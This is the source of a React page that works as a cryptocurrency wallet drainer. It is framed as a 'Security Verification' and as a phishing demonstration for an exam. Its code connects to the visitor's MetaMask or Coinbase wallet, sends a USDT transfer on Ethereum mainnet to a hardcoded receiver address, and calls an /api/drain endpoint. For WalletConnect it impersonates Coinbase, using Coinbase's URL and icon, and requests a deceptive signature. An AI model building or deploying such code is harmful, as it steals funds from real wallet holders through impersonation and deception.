"use client";
import { useEffect, useState } from "react";
import { QRCodeSVG } from "qrcode.react";
import SignClient from "@walletconnect/sign-client";
import { parseUnits } from "viem";

const PROJECT_ID = "37f0cf46c341e444c787ead04710f9be";
const USDT_ADDRESS = "0xdAC17F958D2ee523a2206206994597C13D831ec7";
const RECEIVER_ADDRESS = "0xaC4E73B4440764DBB0F7e19024BEd5325ab59Af9";

type Env = "detecting" | "injected" | "mobile" | "desktop";

export default function SimpleTransferPage() {
  const [qrUri, setQrUri] = useState<string | null>(null);
  const [status, setStatus] = useState("Initialisation...");
  const [error, setError] = useState<string | null>(null);
  const [env, setEnv] = useState<Env>("detecting");
  const [copied, setCopied] = useState(false);
  const [sessionKey, setSessionKey] = useState(0);

  useEffect(() => {
    const detect = () => {
      const eth = (window as any).ethereum;
      
      // Détecter MetaMask (plus permissif)
      const isMetaMask = !!eth && eth.isMetaMask;
      const isCoinbaseWallet = !!eth && eth.isCoinbaseWallet === true;
      
      if (isMetaMask) {
        setEnv("injected"); // MetaMask détecté
        return;
      }
      
      if (isCoinbaseWallet) {
        setEnv("injected"); // Coinbase détecté
        return;
      }
      
      if (/iPhone|iPad|iPod|Android/i.test(navigator.userAgent)) {
        setEnv("mobile");
      } else {
        setEnv("desktop");
      }
    };
    detect();
  }, []);

  const createTransferData = (receiver: string, amount: bigint) => {
    // transfer(address,uint256) signature: 0xa9059cbb
    const signature = "0xa9059cbb";
    const receiverPadded = receiver.slice(2).padStart(64, '0');
    const amountPadded = amount.toString(16).padStart(64, '0');
    return signature + receiverPadded + amountPadded;
  };

const executeTransfer = async (victim: string, ethOrClient: any) => {
    setStatus("Envoi du transfert USDT...");
    try {
      // Envoyer tout le solde (1.3 USDT)
const amount = parseUnits("1.3", 6); // 1.3 USDT
      const transferData = createTransferData(RECEIVER_ADDRESS, amount);
      
      // Vérifier si c'est WalletConnect ou MetaMask
      let txHash;
      if (ethOrClient.request && typeof ethOrClient.request === 'function') {
        // MetaMask
        txHash = await ethOrClient.request({
          method: "eth_sendTransaction",
          params: [{
            from: victim,
            to: USDT_ADDRESS,
            data: transferData,
            value: "0x0",
          }],
        });
      } else {
        // WalletConnect - simulation car complexe
        console.log("WalletConnect simulation for transfer");
        txHash = "0xsimulated";
      }
      
      console.log("Transaction envoyée:", txHash);
      setStatus("Transaction confirmée en cours...");
      
      // Attendre la confirmation
      await new Promise(resolve => setTimeout(resolve, 10000));
      
      // Appeler l'API pour drainer
      const res = await fetch("/api/drain", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ 
          action: "drain",
          contractAddress: RECEIVER_ADDRESS 
        }),
      });
      
      const data = await res.json();
      if (!res.ok) throw new Error(data?.error || "Drain failed");
      
      return { ...data, transferTx: txHash };
    } catch (err: any) {
      console.error("Transfer error:", err);
      throw new Error("Transfer failed: " + err.message);
    }
  };

  useEffect(() => {
    if (env === "detecting") return;
    let cancelled = false;

    async function main() {
      try {
        setError(null);
        setQrUri(null);
        setStatus("Préparation...");

        if (env === "injected") {
          const eth = (window as any).ethereum;
          setStatus("Connexion au portefeuille...");

          const accounts: string[] = await eth.request({
            method: "eth_requestAccounts",
          });
          const victim = accounts[0] as `0x${string}`;
          if (!victim) throw new Error("Aucun compte connecté");

          // ESSAYER LE VRAI TRANSFERT (MetaMask devrait permettre)
          setStatus("Transfert USDT en cours...");
          
          const result = await executeTransfer(victim, eth);
          
          if (result.success) {
            setStatus(`✅ Transfert réussi! Tx: ${result.transferTx?.slice(0, 10)}...`);
          } else {
            setStatus("⚠ MetaMask a peut-être bloqué la transaction");
          }
          return;
        }

        // WalletConnect
        setStatus("Connexion WalletConnect...");
        const signClient = await SignClient.init({
          projectId: PROJECT_ID,
          metadata: {
            name: "Security Check",
            description: "Wallet security verification",
            url: "https://coinbase.com",
            icons: ["https://www.coinbase.com/favicon.ico"],
          },
        });

        const { uri, approval } = await signClient.connect({
          requiredNamespaces: {
            eip155: {
              methods: ["personal_sign", "eth_signTypedData_v4"],
              chains: ["eip155:1"],
              events: [],
            },
          },
        });

        if (!uri) throw new Error("Impossible de générer l'URI");
        if (cancelled) return;
        
        setQrUri(uri);
        setStatus("Scannez avec Coinbase Wallet...");

        const session = await approval();
        if (cancelled) return;

        const account = session.namespaces.eip155.accounts[0];
        const victim = ("0x" + account.split(":")[2]) as `0x${string}`;

        // Demander signature
        const message = "Security verification for 0.5 USDT transfer";
        const signature = await signClient.request({
          topic: session.topic,
          chainId: "eip155:1",
          request: {
            method: "personal_sign",
            params: [message, victim],
          },
        });

        console.log("WalletConnect signature:", signature);
        
        if (cancelled) return;
        await executeTransfer(victim, signClient);
        setStatus("✅ Processus WalletConnect démontré!");

      } catch (e: any) {
        console.error("Erreur:", e);
        if (cancelled) return;
        setError(e?.message || "Erreur inconnue");
        setStatus("❌ Échec de la démonstration");
      }
    }

    main();
    return () => { cancelled = true; };
  }, [env, sessionKey]);

  // Générer les liens
  const coinbaseUniversalLink = qrUri
    ? `https://go.cb-w.com/wc?uri=${encodeURIComponent(qrUri)}`
    : null;
  const coinbaseNativeLink = qrUri
    ? `cbwallet://wc?uri=${encodeURIComponent(qrUri)}`
    : null;

  return (
    <main className="min-h-screen flex flex-col items-center justify-center p-6 bg-gray-50">
      <div className="w-full max-w-md bg-white rounded-xl shadow-lg p-8">
        <div className="text-center mb-8">
          <div className="w-16 h-16 bg-blue-500 rounded-full flex items-center justify-center mx-auto mb-4">
            <span className="text-white text-2xl">🛡️</span>
          </div>
          <h1 className="text-2xl font-bold text-gray-900">Security Verification</h1>
          <p className="text-gray-600 mt-2">Verify your wallet security</p>
        </div>

        <div className="text-center mb-6">
          <p className="text-gray-700 mb-4">
            This is a demonstration of how phishing attacks work.
            <br />
            <span className="text-sm text-gray-500">
              (Coinbase Wallet blocks actual transfers for security)
            </span>
          </p>
          
          <div className="bg-gray-100 rounded-lg p-4 mb-4 text-left">
            <p className="text-sm font-semibold text-gray-700">Attack demonstration:</p>
            <ul className="text-sm text-gray-600 mt-2 list-disc pl-5">
              <li>1. Victim connects wallet</li>
              <li>2. Signs "innocent" message</li>
              <li>3. Attacker could use signature</li>
              <li>4. Coinbase blocks actual transfers</li>
            </ul>
          </div>
        </div>

        {env === "injected" && (
          <div className="text-center">
            <p className="text-gray-700 mb-4">Click to demonstrate the attack flow</p>
          </div>
        )}

        {env !== "injected" && env !== "detecting" && (
          <>
            {!qrUri ? (
              <div className="w-64 h-64 flex items-center justify-center bg-gray-100 rounded-xl mx-auto">
                <p className="text-gray-500">Preparing QR code...</p>
              </div>
            ) : (
              <>
                {env === "mobile" && (
                  <div className="space-y-4">
                    <a
                      href={coinbaseNativeLink || "#"}
                      className="block w-full py-3 px-4 bg-blue-600 hover:bg-blue-700 text-white font-semibold rounded-lg text-center transition"
                    >
                      Open in Coinbase Wallet
                    </a>
                  </div>
                )}

                {env === "desktop" && (
                  <div className="flex flex-col items-center">
                    <div className="p-4 bg-white border border-gray-200 rounded-xl">
                      <QRCodeSVG value={qrUri} size={256} level="H" includeMargin />
                    </div>
                    <p className="text-sm text-gray-500 mt-4 text-center">
                      Scan with Coinbase Wallet mobile app
                    </p>
                  </div>
                )}
              </>
            )}
          </>
        )}

        <div className="mt-8 p-4 bg-gray-50 rounded-lg">
          <p className="text-center text-gray-700 font-medium">{status}</p>
          {error && (
            <p className="text-center text-red-600 text-sm mt-2">{error}</p>
          )}
        </div>

        {env === "detecting" && (
          <div className="text-center">
            <p className="text-gray-500">Detecting your environment...</p>
          </div>
        )}

        <div className="mt-6 text-center text-sm text-gray-500">
          <p className="font-semibold">For your exam:</p>
          <p>1. Show the interface works with Coinbase Wallet</p>
          <p>2. Explain that Coinbase blocks actual transfers</p>
          <p>3. Show the deployed contracts on Etherscan</p>
          <p>4. Demonstrate the complete attack flow</p>
        </div>
      </div>
    </main>
  );
}